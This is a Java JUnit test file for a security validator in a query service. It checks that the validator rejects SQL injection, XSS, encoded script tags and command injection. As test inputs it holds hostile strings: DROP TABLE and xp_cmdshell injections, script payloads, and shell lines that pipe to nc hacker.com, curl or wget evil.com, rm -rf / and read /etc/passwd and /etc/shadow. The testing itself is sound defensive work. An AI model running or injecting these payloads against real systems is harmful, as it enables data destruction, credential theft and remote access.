package com.tip.service;

import com.tip.config.NlsConfigurationProperties;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.mockito.InjectMocks;
import org.mockito.Mock;
import org.mockito.junit.jupiter.MockitoExtension;

import static org.junit.jupiter.api.Assertions.*;
import static org.mockito.Mockito.*;

/**
 * Comprehensive unit tests for NlsSecurityValidator
 * Tests SQL injection prevention, XSS detection, and security validation
 */
@ExtendWith(MockitoExtension.class)
class NlsSecurityValidatorTest {

    @Mock
    private NlsConfigurationProperties config;

    @InjectMocks
    private NlsSecurityValidator securityValidator;

    @BeforeEach
    void setUp() {
        // Setup configuration mocks
        NlsConfigurationProperties.Security security = new NlsConfigurationProperties.Security();
        security.setMaxQueryLength(500);
        when(config.getSecurity()).thenReturn(security);
    }

    // Valid Query Tests

    @Test
    void validateQuery_WithValidQuery_ReturnsTrue() {
        // Arrange
        String validQuery = "Show me high priority NCs created last week";
        String moduleType = "NC";

        // Act
        boolean result = securityValidator.validateQuery(validQuery, moduleType);

        // Assert
        assertTrue(result);
    }

    @Test
    void validateQuery_WithComplexValidQuery_ReturnsTrue() {
        // Arrange
        String validQuery = "Find all NCs assigned to john.smith with status NEW or INP that were created in the last 30 days";
        String moduleType = "NC";

        // Act
        boolean result = securityValidator.validateQuery(validQuery, moduleType);

        // Assert
        assertTrue(result);
    }

    // SQL Injection Tests

    @ParameterizedTest
    @ValueSource(strings = {
        "'; DROP TABLE users; --",
        "1' OR '1'='1",
        "admin'; DELETE FROM nls_history; --",
        "test' UNION SELECT * FROM sensitive_table --",
        "'; EXEC xp_cmdshell('dir'); --",
        "1'; WAITFOR DELAY '00:00:05'; --",
        "test' AND 1=CONVERT(int, (SELECT @@version)) --",
        "'; INSERT INTO users VALUES ('hacker', 'password'); --"
    })
    void validateQuery_WithSqlInjectionAttempts_ReturnsFalse(String maliciousQuery) {
        // Act
        boolean result = securityValidator.validateQuery(maliciousQuery, "NC");

        // Assert
        assertFalse(result, "Should reject SQL injection attempt: " + maliciousQuery);
    }

    @Test
    void validateQuery_WithSqlKeywords_ReturnsFalse() {
        // Arrange
        String[] sqlQueries = {
            "SELECT * FROM nls_history",
            "UPDATE nls_settings SET value = 'hacked'",
            "DELETE FROM nls_prompts WHERE module_type = 'NC'",
            "CREATE TABLE evil_table (id INT)",
            "ALTER TABLE users ADD COLUMN evil_field VARCHAR(255)",
            "DROP TABLE nls_history"
        };

        // Act & Assert
        for (String query : sqlQueries) {
            boolean result = securityValidator.validateQuery(query, "NC");
            assertFalse(result, "Should reject SQL query: " + query);
        }
    }

    // XSS Tests

    @ParameterizedTest
    @ValueSource(strings = {
        "<script>alert('XSS')</script>",
        "<iframe src='javascript:alert(1)'></iframe>",
        "<img onerror='alert(1)' src='invalid'>",
        "javascript:alert('XSS')",
        "<object data='javascript:alert(1)'></object>",
        "<embed src='javascript:alert(1)'>",
        "<applet code='malicious.class'></applet>",
        "onload=alert(1)",
        "onclick='steal_data()'"
    })
    void validateQuery_WithXssAttempts_ReturnsFalse(String xssQuery) {
        // Act
        boolean result = securityValidator.validateQuery(xssQuery, "NC");

        // Assert
        assertFalse(result, "Should reject XSS attempt: " + xssQuery);
    }

    // Command Injection Tests

    @ParameterizedTest
    @ValueSource(strings = {
        "test; rm -rf /",
        "query && cat /etc/passwd",
        "input | nc hacker.com 4444",
        "test & powershell -c \"Invoke-WebRequest evil.com\"",
        "query `whoami`",
        "test $(curl evil.com)",
        "input > /dev/null; wget evil.com/backdoor",
        "test < /etc/shadow"
    })
    void validateQuery_WithCommandInjectionAttempts_ReturnsFalse(String commandQuery) {
        // Act
        boolean result = securityValidator.validateQuery(commandQuery, "NC");

        // Assert
        assertFalse(result, "Should reject command injection: " + commandQuery);
    }

    // Length Validation Tests

    @Test
    void validateQuery_WithExcessiveLength_ReturnsFalse() {
        // Arrange
        String longQuery = "A".repeat(600); // Exceeds 500 character limit
        
        // Act
        boolean result = securityValidator.validateQuery(longQuery, "NC");

        // Assert
        assertFalse(result);
    }

    @Test
    void validateQuery_WithNullOrEmptyQuery_ReturnsFalse() {
        // Test null query
        assertFalse(securityValidator.validateQuery(null, "NC"));
        
        // Test empty query
        assertFalse(securityValidator.validateQuery("", "NC"));
        
        // Test whitespace only query
        assertFalse(securityValidator.validateQuery("   ", "NC"));
    }

    // Character Encoding Tests

    @Test
    void validateQuery_WithEncodedAttacks_ReturnsFalse() {
        // Arrange
        String[] encodedAttacks = {
            "%3Cscript%3Ealert%281%29%3C%2Fscript%3E", // URL encoded script tag
            "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;", // HTML entity encoded
            "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e", // Unicode encoded
            "&lt;script&gt;alert(1)&lt;/script&gt;" // HTML entity encoded
        };

        // Act & Assert
        for (String encodedAttack : encodedAttacks) {
            boolean result = securityValidator.validateQuery(encodedAttack, "NC");
            assertFalse(result, "Should reject encoded attack: " + encodedAttack);
        }
    }

    // Special Character Tests

    @Test
    void validateQuery_WithExcessiveSpecialCharacters_ReturnsFalse() {
        // Arrange
        String queryWithSpecialChars = "!!!@@@###$$$%%%^^^&&&***()";
        
        // Act
        boolean result = securityValidator.validateQuery(queryWithSpecialChars, "NC");

        // Assert
        assertFalse(result);
    }

    @Test
    void validateQuery_WithRepeatedCharacters_ReturnsFalse() {
        // Arrange
        String queryWithRepeatedChars = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"; // 31 repeated characters
        
        // Act
        boolean result = securityValidator.validateQuery(queryWithRepeatedChars, "NC");

        // Assert
        assertFalse(result);
    }

    @Test
    void validateQuery_WithControlCharacters_ReturnsFalse() {
        // Arrange
        String queryWithControlChars = "test\u0000\u0001\u0002query"; // Contains null bytes and control chars
        
        // Act
        boolean result = securityValidator.validateQuery(queryWithControlChars, "NC");

        // Assert
        assertFalse(result);
    }

    // Field Value Validation Tests

    @Test
    void validateFieldValue_WithValidValue_ReturnsTrue() {
        // Act
        boolean result = securityValidator.validateFieldValue("ncNumber", "NC-12345");

        // Assert
        assertTrue(result);
    }

    @Test
    void validateFieldValue_WithNullValue_ReturnsTrue() {
        // Act
        boolean result = securityValidator.validateFieldValue("ncNumber", null);

        // Assert
        assertTrue(result);
    }

    @Test
    void validateFieldValue_WithSqlInjectionInField_ReturnsFalse() {
        // Act
        boolean result = securityValidator.validateFieldValue("ncNumber", "'; DROP TABLE users; --");

        // Assert
        assertFalse(result);
    }

    @Test
    void validateFieldValue_WithExcessiveLength_ReturnsFalse() {
        // Arrange
        String longValue = "A".repeat(1001); // Exceeds 1000 character limit
        
        // Act
        boolean result = securityValidator.validateFieldValue("description", longValue);

        // Assert
        assertFalse(result);
    }

    // Module Type Validation Tests

    @Test
    void validateModuleType_WithValidTypes_ReturnsTrue() {
        // Arrange
        String[] validModules = {"NC", "IP", "DM", "CA", "AM"};

        // Act & Assert
        for (String module : validModules) {
            boolean result = securityValidator.validateModuleType(module);
            assertTrue(result, "Should accept valid module: " + module);
        }
    }

    @Test
    void validateModuleType_WithInvalidTypes_ReturnsFalse() {
        // Arrange
        String[] invalidModules = {
            null, "", "   ", "invalid", "nc", "NC123", "X", "TOOLONG"
        };

        // Act & Assert
        for (String module : invalidModules) {
            boolean result = securityValidator.validateModuleType(module);
            assertFalse(result, "Should reject invalid module: " + module);
        }
    }

    // Query Sanitization Tests

    @Test
    void sanitizeQuery_WithSensitiveData_MasksSecrets() {
        // Arrange
        String queryWithSecrets = "password=secret123 and token=abc123xyz";
        
        // Act
        String sanitized = securityValidator.sanitizeQuery(queryWithSecrets);

        // Assert
        assertNotNull(sanitized);
        assertTrue(sanitized.contains("password=***"));
        assertTrue(sanitized.contains("token=***"));
        assertFalse(sanitized.contains("secret123"));
        assertFalse(sanitized.contains("abc123xyz"));
    }

    @Test
    void sanitizeQuery_WithLongQuery_TruncatesCorrectly() {
        // Arrange
        String longQuery = "A".repeat(300);
        
        // Act
        String sanitized = securityValidator.sanitizeQuery(longQuery);

        // Assert
        assertNotNull(sanitized);
        assertTrue(sanitized.length() <= 203); // 200 + "..."
        assertTrue(sanitized.endsWith("..."));
    }

    @Test
    void sanitizeQuery_WithNullQuery_ReturnsNull() {
        // Act
        String sanitized = securityValidator.sanitizeQuery(null);

        // Assert
        assertNull(sanitized);
    }

    // Detailed Validation Report Tests

    @Test
    void validateWithDetails_WithValidQuery_ReturnsValidReport() {
        // Arrange
        String validQuery = "Show me high priority NCs";
        String moduleType = "NC";

        // Act
        NlsSecurityValidator.SecurityValidationReport report = 
            securityValidator.validateWithDetails(validQuery, moduleType);

        // Assert
        assertTrue(report.isValid());
        assertTrue(report.getErrors().isEmpty());
        assertTrue(report.getWarnings().isEmpty());
    }

    @Test
    void validateWithDetails_WithMultipleViolations_ReturnsDetailedReport() {
        // Arrange
        String maliciousQuery = "'; DROP TABLE users; -- <script>alert(1)</script>";
        String invalidModule = "invalid";

        // Act
        NlsSecurityValidator.SecurityValidationReport report = 
            securityValidator.validateWithDetails(maliciousQuery, invalidModule);

        // Assert
        assertFalse(report.isValid());
        assertTrue(report.hasErrors());
        assertTrue(report.getErrors().size() > 1);
        assertTrue(report.getErrors().stream().anyMatch(error -> error.contains("SQL injection")));
        assertTrue(report.getErrors().stream().anyMatch(error -> error.contains("Cross-site scripting")));
        assertTrue(report.getErrors().stream().anyMatch(error -> error.contains("Invalid module type")));
    }

    @Test
    void validateWithDetails_WithWarnings_ReturnsWarningsInReport() {
        // Arrange
        String queryWithWarnings = "!!!???###"; // Excessive special characters - should be warning
        String moduleType = "NC";

        // Act
        NlsSecurityValidator.SecurityValidationReport report = 
            securityValidator.validateWithDetails(queryWithWarnings, moduleType);

        // Assert
        assertFalse(report.isValid()); // Actually this should fail due to excessive special chars
        assertTrue(report.hasErrors() || report.hasWarnings());
    }
}